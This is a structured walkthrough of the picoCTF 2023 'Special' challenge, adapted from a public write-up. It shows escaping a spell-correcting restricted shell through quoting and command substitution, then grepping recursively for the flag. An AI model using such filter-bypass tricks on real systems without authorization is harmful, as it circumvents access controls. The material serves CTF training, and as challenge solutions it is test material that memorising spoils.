# Special

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-7F375343796B7F62`
> Repository: Cajac/picoCTF-Writeups
> Original path: picoCTF_2023/General_Skills/Special.md
> Source: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/General_Skills/Special.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** picoCTF
**Difficulty:** medium

## Description

Challenge link: https://learn.cylabacademy.org/library/377

## Concept

Challenge link: https://learn.cylabacademy.org/library/377

## Objective

Reproduce the documented solution for Special and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Challenge information
- Connect to the server
- Try different commands
- Try to launch a real shell

## Tools

file

## Phases

### analysis: Challenge information

Challenge link: https://learn.cylabacademy.org/library/377

**Expected:** Level: Medium
Points: 300
Tags: picoCTF 2023, General Skills, bash, ssh
Meta Tags: Walkthrough, Walk-through, Write-up, Writeup
Author: LT 'SYREAL' JONES

Description:
Don't power users get tired of making spelling mistakes in the shell? Not anymore! 
Enter Special, the Spell Checked Interface for Affecting Linux. 
Now, every word is properly spelled and capitalized... automatically and behind-the-scenes! 

Be the first to test Special in beta, and feel free to tell us all about how Special 
streamlines every development process that you face. When your co-workers see your 
amazing shell interface, just tell them: That's Special (TM)

Start your instance to see connection details.
ssh -p 63243 ctf-player@saturn.picoctf.net
The password is 3f39b042
 
Hints:
1. Experiment with different shell syntax

### analysis: Connect to the server

Start by connecting to the server with SSH

```bash
┌──(kali㉿kali)-[/mnt/…/picoCTF/picoCTF_2023/General_Skills/Special]
└─$ ssh -p 63243 ctf-player@saturn.picoctf.net
The authenticity of host '[saturn.picoctf.net]:63243 ([{target_ip}]:63243)' can't be established.
ED25519 key fingerprint is SHA256:tJ0wuU5yBvNO/FrkHmR9iY36VJClMhKV+Hq2sxqKFmg.
This key is not known by any other names.
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[saturn.picoctf.net]:63243' (ED25519) to the list of known hosts.
ctf-player@saturn.picoctf.net's password:
<REDACTED_SECRET> to Ubuntu 20.04.3 LTS (GNU/Linux 5.19.0-1024-aws x86_64)

 * Documentation:  https://help.ubuntu.com
 * Management:     https://landscape.canonical.com
 * Support:        https://ubuntu.com/advantage

This system has been minimized by removing packages and content that are
not required on a system that users do not log into.

To restore this content, you can run the 'unminimize' command.

The programs included with the Ubuntu system are free software;
the exact distribution terms for each program are described in the
individual files in /usr/share/doc/*/copyright.

Ubuntu comes with ABSOLUTELY NO WARRANTY, to the extent permitted by
applicable law.

Special$
```

### analysis: Try different commands

Let's try some sample commands As said in the challenge description, the commands are spell-checked and Capitalized.

```bash
Special$ ls
Is
sh: 1: Is: not found
Special$ pwd
Pod
sh: 1: Pod: not found
Special$ id
Id
sh: 1: Id: not found
```

### exploitation: Try to launch a real shell

Then I tried to launch a new real shell Nope, not allowed or didn't work.

```bash
Special$ bash
Why go back to an inferior shell?
Special$ sh
Why go back to an inferior shell?
Special$ csh
Why go back to an inferior shell?
Special$ zsh
Why go back to an inferior shell?
Special$ $0
I
sh: 1: I: not found
```

### exploitation: Experiment with different shell syntax

Next, I followed the hint to experiment with different shell syntax. I tried to quote commands with ' and " This worked for some commands like pwd and grep I also tried command substitution. This also worked some what on commands like ls So there is a file or directory called blargh in the current directory (which is /home/ctf-player).

```bash
Special$ 'ls'
Also
sh: 1: Also: not found
Special$ "ls"
Also
sh: 1: Also: not found
```

### exploitation: Experiment with different shell syntax (command 2)

Next, I followed the hint to experiment with different shell syntax. I tried to quote commands with ' and " This worked for some commands like pwd and grep I also tried command substitution. This also worked some what on commands like ls So there is a file or directory called blargh in the current directory (which is /home/ctf-player).

```bash
Special$ "pwd"
"pwd"
/home/ctf-player

Special$ "grep"
"grep"
Usage: grep [OPTION]... PATTERNS [FILE]...
Try 'grep --help' for more information.
```

### exploitation: Experiment with different shell syntax (command 3)

Next, I followed the hint to experiment with different shell syntax. I tried to quote commands with ' and " This worked for some commands like pwd and grep I also tried command substitution. This also worked some what on commands like ls So there is a file or directory called blargh in the current directory (which is /home/ctf-player).

```bash
Special$ $(ls)
$(ls)
sh: 1: blargh: not found
```

### flag_recovery: Get the flag

Now we ought to be able to get the flag by grepping for anything (.) recursively And there we have the flag. For additional information, please see the references below.

```bash
Special$ "grep" -r . *
"grep" or . *
grep: .: Is a directory
grep: blargh: Is a directory

Special$ "grep" -"r" . *
"grep" -"r" . *
blargh/flag.txt:<REDACTED_FLAG>
```

## Source

- Repository: `Cajac/picoCTF-Writeups`
- Path: `picoCTF_2023/General_Skills/Special.md`
- Commit: `294db2d7d9e1280a11735a2e0d68c72338fec598`
- URL: https://github.com/Cajac/picoCTF-Writeups/blob/294db2d7d9e1280a11735a2e0d68c72338fec598/picoCTF_2023/General_Skills/Special.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
